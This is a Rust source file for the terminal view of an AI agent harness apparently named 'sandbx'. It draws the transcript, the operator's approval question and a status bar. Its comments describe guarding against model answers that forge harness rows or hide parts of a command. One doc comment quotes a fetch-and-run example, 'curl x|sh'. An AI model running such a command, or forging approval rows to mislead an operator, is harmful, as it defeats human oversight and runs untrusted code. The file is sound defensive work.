//! The layout: the transcript, the question being asked of the operator under it, and a
//! one-line status bar.
//!
//! Draws state and reads none, so a test renders into a `TestBackend` and asserts on cells
//! rather than on a running terminal.

use ratatui::Frame;
use ratatui::buffer::CellWidth;
use ratatui::layout::{Constraint, Layout, Rect};
use ratatui::style::{Modifier, Style};
use ratatui::text::{Line, Span, Text};
use ratatui::widgets::{Paragraph, Wrap};

use crate::transcript::{Kind, Place, Tokens, Transcript};

/// The character that says sandbx wrote a row, and that no entry's text may draw. Not
/// ASCII: `|` or `>` is plausible in prose, and stripping either would mangle shell
/// pipelines. Draw, not contain — `transcript::forgeable` strips the confusables too.
pub(crate) const GUTTER_MARK: char = '│';

/// [`GUTTER_MARK`] as it is drawn: the mark, then the space separating it from the row.
const GUTTER: &str = "│ ";

/// Which way to scroll a question, by the page.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Page {
    /// Towards its last row.
    Down,
    /// Towards its first.
    Up,
}

/// How much of the question a pane shows.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Shown {
    /// None of it: nothing is asked, or the pane has no room for a row of it.
    Undrawn,
    /// Some rows, the last not among them.
    More,
    /// The last row: all of it where it fits, else the end of it.
    End,
}

/// Draw one frame: the whole transcript, tail-aligned, and the call being run under its last
/// line, the question under that when one is being asked, and the status bar under that.
///
/// The question takes its rows from the transcript and never the other way round. In a pane
/// too short for all of it, a page of its rows is drawn with a row under them saying which,
/// and [`Transcript::scroll`] moves it; [`shown`] says how much of it that is.
pub fn draw(frame: &mut Frame, transcript: &Transcript) {
    let area = frame.area();

    let docked = Dock::of(transcript, area.width, area.height);
    let [body, dock, bar] = Layout::vertical([
        Constraint::Min(0),
        Constraint::Length(docked.as_ref().map_or(0, Dock::height)),
        Constraint::Length(1),
    ])
    .areas(area);

    let paragraph = Paragraph::new(text(transcript)).wrap(Wrap { trim: false });

    // Auto-follow is measured after wrapping, not counted off entries: a wrapped answer has
    // more rows than newlines, and scrolling by the smaller figure strands the tail off-screen.
    let rows = paragraph.line_count(body.width);
    let scroll = u16::try_from(rows.saturating_sub(usize::from(body.height))).unwrap_or(u16::MAX);

    frame.render_widget(paragraph.scroll((scroll, 0)), body);
    if let Some(docked) = docked {
        docked.draw(frame, dock);
    }
    frame.render_widget(status(transcript), bar);
}

/// How much of the question [`draw`] puts in a pane of `width` by `height`.
///
/// For a caller about to wait on keys: an answer to a question whose last row was never
/// drawn is consent to a command, a write or an edit partly unread (#539, #563).
pub fn shown(transcript: &Transcript, width: u16, height: u16) -> Shown {
    match Dock::of(transcript, width, height) {
        None => Shown::Undrawn,
        Some(dock) if dock.top + usize::from(dock.visible) < dock.total => Shown::More,
        Some(_) => Shown::End,
    }
}

/// Where `transcript`'s question stands after a `page` in a pane of `width` by `height`.
pub(crate) fn scrolled(transcript: &Transcript, page: Page, width: u16, height: u16) -> Place {
    let top = Dock::of(transcript, width, height).map_or(0, |dock| {
        // One row short of a page, so the last row read is still there to go on from; and
        // never more than a page, or a row would go by undrawn.
        let step = usize::from(dock.visible).saturating_sub(1).max(1);
        match page {
            Page::Down => (dock.top + step).min(dock.last_top()),
            Page::Up => dock.top.saturating_sub(step),
        }
    });

    Place { top, width, height }
}

/// The most columns one cluster of a question may take, and so the fewest a pane may have to
/// be asked in. Two would do for CJK and emoji; four leaves Indic conjuncts as written.
const WIDEST: u16 = 4;

/// The most characters one cluster of a question may hold: past any written letter, and far
/// short of the 65,536 columns that wrap a `u16`.
const LONGEST: usize = 16;

/// `line` with every cluster ratatui would leave out of a question spelled instead.
///
/// It skips a cluster of no width, and one wider than the pane, without a trace: a `;` under
/// eighty spacing marks is one cluster, and dropping it turns `true ;… || curl x|sh` into a
/// command that never runs `curl`.
pub(crate) fn drawable(line: &str) -> String {
    let span = Span::raw(line);
    let mut out = String::with_capacity(line.len());

    for cluster in span.styled_graphemes(Style::new()) {
        // The wrapper's own measure: `Span::width` gives some marks none that it counts.
        let width = cluster.symbol.cell_width();
        // Counted as well, that measure being a `u16`: enough marks wrap it round to one.
        let short = cluster.symbol.chars().nth(LONGEST).is_none();
        if short && (1..=WIDEST).contains(&width) {
            out.push_str(cluster.symbol);
            continue;
        }
        for c in cluster.symbol.chars() {
            // The base is drawn on its own once what follows it is spelled.
            if c.is_ascii() {
                out.push(c);
            } else {
                out.extend(c.escape_unicode());
            }
        }
    }

    out
}

/// The rows a question takes in one pane: all of it, or a page with a row saying which.
struct Dock {
    question: Paragraph<'static>,
    /// The question's rows once wrapped.
    total: usize,
    /// The first row drawn, and how many are.
    top: usize,
    visible: u16,
    /// Drawn under the rows of the question, in order, and how many rows each takes.
    under: Vec<(Paragraph<'static>, u16)>,
}

impl Dock {
    /// `None` where nothing is asked, or where the pane has no room for a row of it.
    fn of(transcript: &Transcript, width: u16, height: u16) -> Option<Self> {
        let rows = transcript.question();
        // Narrower than a cluster `drawable` lets through, which would then go undrawn.
        if rows.is_empty() || width < WIDEST {
            return None;
        }
        // The bar keeps its row.
        let room = height.checked_sub(1)?;
        let hint = transcript.hinted().map(|hint| measured(hint, width));

        // The blank row above it is the first thing to go, before any row is paged.
        for spaced in [true, false] {
            let question = question_paragraph(rows, spaced);
            let total = question.line_count(width);
            if let Ok(visible) = u16::try_from(total)
                && visible <= room
            {
                return Some(Self {
                    question,
                    total,
                    top: 0,
                    visible,
                    // Left off where it does not fit: the question alone is still all there.
                    under: hint
                        .into_iter()
                        .filter(|(_, rows)| *rows <= room - visible)
                        .collect(),
                });
            }
        }

        let question = question_paragraph(rows, false);
        let total = question.line_count(width);
        // ratatui scrolls by a `u16`: past that the end could never be drawn, and a page
        // stuck short of it must not be taken for it.
        u16::try_from(total).ok()?;

        // Measured with every number at its longest, so a page is the same height wherever
        // it stands.
        let (_, which_rows) = measured(&which(total, total, total), width);
        let mut visible = room.checked_sub(which_rows).filter(|rows| *rows > 0)?;
        let hint = hint.filter(|(_, rows)| *rows < visible);
        visible -= hint.as_ref().map_or(0, |(_, rows)| *rows);

        let place = transcript.place();
        let mut dock = Self {
            question,
            total,
            top: 0,
            visible: visible.min(u16::try_from(total).unwrap_or(u16::MAX)),
            under: Vec::new(),
        };
        if (place.width, place.height) == (width, height) {
            dock.top = place.top.min(dock.last_top());
        }
        let which = which(
            dock.top + 1,
            dock.top + usize::from(dock.visible),
            dock.total,
        );
        dock.under = hint
            .into_iter()
            .chain([(marked(&which), which_rows)])
            .collect();
        Some(dock)
    }

    /// The first row drawn when the last one is.
    fn last_top(&self) -> usize {
        self.total.saturating_sub(usize::from(self.visible))
    }

    fn height(&self) -> u16 {
        self.visible + self.under.iter().map(|(_, rows)| rows).sum::<u16>()
    }

    fn draw(self, frame: &mut Frame, area: Rect) {
        // In range: `of` refuses a question of more rows than a `u16` holds.
        let top = u16::try_from(self.top).unwrap_or(u16::MAX);
        let mut at = Rect {
            height: self.visible.min(area.height),
            ..area
        };
        frame.render_widget(self.question.scroll((top, 0)), at);

        for (row, rows) in self.under {
            at = Rect {
                y: at.bottom(),
                height: rows.min(area.bottom().saturating_sub(at.bottom())),
                ..area
            };
            frame.render_widget(row, at);
        }
    }
}

/// The row under a page of a question, saying which rows of it these are.
fn which(first: usize, last: usize, total: usize) -> String {
    format!("sandbx: rows {first}-{last} of {total}. pgdn / pgup to read it, [n]o to refuse")
}

/// `row` as [`marked`], and the rows it wraps to.
fn measured(row: &str, width: u16) -> (Paragraph<'static>, u16) {
    let row = marked(row);
    let rows = u16::try_from(row.line_count(width)).unwrap_or(u16::MAX);
    (row, rows)
}

/// The transcript as the screen drew it, unstyled, for a terminal the screen has given
/// back: the alternate screen takes every row with it, the answer among them.
pub fn plain(transcript: &Transcript) -> String {
    let mut out = String::new();

    for (_, row) in rows(transcript) {
        out.push_str(&row);
        out.push('\n');
    }

    out
}

/// `rows` of the question as [`GUTTER`]ed lines, under a blank row where `spaced`. The mark
/// is the only thing here an answer cannot draw, which is why it is a mark and not a rule: an
/// answer containing one could draw a boundary.
fn question_paragraph(rows: &[String], spaced: bool) -> Paragraph<'static> {
    let blank = spaced.then(Line::default);
    let lines: Vec<Line<'static>> = blank
        .into_iter()
        .chain(rows.iter().map(|row| marked_line(row)))
        .collect();

    Paragraph::new(Text::from(lines)).wrap(Wrap { trim: false })
}

fn marked(row: &str) -> Paragraph<'static> {
    Paragraph::new(marked_line(row)).wrap(Wrap { trim: false })
}

fn marked_line(row: &str) -> Line<'static> {
    Line::from(Span::styled(
        format!("{GUTTER}{row}"),
        Style::new().add_modifier(Modifier::BOLD),
    ))
}

/// The transcript as rows, one blank row between entries, and each call being run after the
/// last of them.
///
/// The call is a row here and not an entry, which is why [`plain`] never has it: it is drawn
/// where the line saying how it ended will go, wearing the same mark, and is gone when that
/// line arrives. "Running" is all it claims: the call may still be refused after approval,
/// and no entry is left to say otherwise (#517). The state leads the row, so it is never the part
/// of a long command that wraps off, and tells the row from a settled line, which ends in
/// its outcome.
fn text(transcript: &Transcript) -> Text<'static> {
    let mut lines: Vec<Line<'static>> = rows(transcript)
        .map(|(kind, row)| match kind {
            Some(kind) => Line::from(Span::styled(row, style(kind))),
            None => Line::default(),
        })
        .collect();

    for call in transcript.running() {
        lines.push(Line::default());
        lines.push(marked_line(&format!("sandbx: running {call}")));
    }

    Text::from(lines)
}

/// Every row with its gutter, and the kind it is styled as; `None` for the blank row between
/// two entries. One builder for both renderings, so [`plain`] cannot lose the gutter.
fn rows(transcript: &Transcript) -> impl Iterator<Item = (Option<Kind>, String)> {
    transcript
        .entries()
        .iter()
        .enumerate()
        .flat_map(|(at, entry)| {
            let gap = (at > 0).then(|| (None, String::new()));
            let body = entry
                .text
                .split('\n')
                .enumerate()
                .map(|(n, row)| (Some(entry.kind), format!("{}{row}", gutter(entry.kind, n))));

            gap.into_iter().chain(body)
        })
}

/// What marks row `n` of an entry as the harness speaking, or as something it was told.
/// [`GUTTER`] is the whole claim that sandbx wrote the row, drawn only here: [`Transcript`]
/// strips the mark and its confusables from entry text, or an answer with its own
/// `sandbx: bash … — ran` would render as a free-standing row in the gate's grammar —
/// modifiers don't help, a terminal dropping them renders a forged row and a real one alike.
/// Every row, not just the first, since a forged line can sit mid-entry — also why a break
/// inside a [`Kind::Note`] is spelled rather than kept.
/// Inline in the paragraph's text, not a separate column: survivable only because no entry
/// text can draw the mark, not because the column is defended — an area of its own would
/// retire the question.
fn gutter(kind: Kind, n: usize) -> &'static str {
    match (kind, n) {
        (Kind::Note, _) => GUTTER,
        (Kind::Prompt, 0) => "> ",
        // Aligned under the two above, so a row is read against them rather than measured.
        (Kind::Prompt | Kind::Answer | Kind::Reasoning, _) => "  ",
    }
}

/// How one kind of entry is set apart from the model's answer. Modifiers, not colours: on
/// a terminal with no palette a colour falls back to the default foreground, making a
/// reasoning line and a refusal read alike.
fn style(kind: Kind) -> Style {
    match kind {
        Kind::Prompt => Style::new().add_modifier(Modifier::BOLD),
        Kind::Answer => Style::new(),
        Kind::Reasoning => Style::new().add_modifier(Modifier::DIM | Modifier::ITALIC),
        Kind::Note => Style::new().add_modifier(Modifier::BOLD | Modifier::DIM),
    }
}

/// The status bar: what the turn has spent, and what a key does.
fn status(transcript: &Transcript) -> Paragraph<'static> {
    let mut fields = vec![format!("rounds {}", transcript.rounds())];

    // Each is absent until reported, never a zero: `0 in` would read as a turn that sent
    // nothing rather than one whose count hasn't arrived yet.
    let Tokens { input, output } = transcript.tokens();
    let spend: Vec<String> = [
        input.map(|n| format!("{n} in")),
        output.map(|n| format!("{n} out")),
    ]
    .into_iter()
    .flatten()
    .collect();
    if !spend.is_empty() {
        fields.push(spend.join(" / "));
    }

    fields.push("ctrl-c interrupts".to_string());

    Paragraph::new(Line::from(fields.join(" · ")))
        .style(Style::new().add_modifier(Modifier::REVERSED))
}

#[cfg(test)]
#[path = "view_tests.rs"]
mod tests;
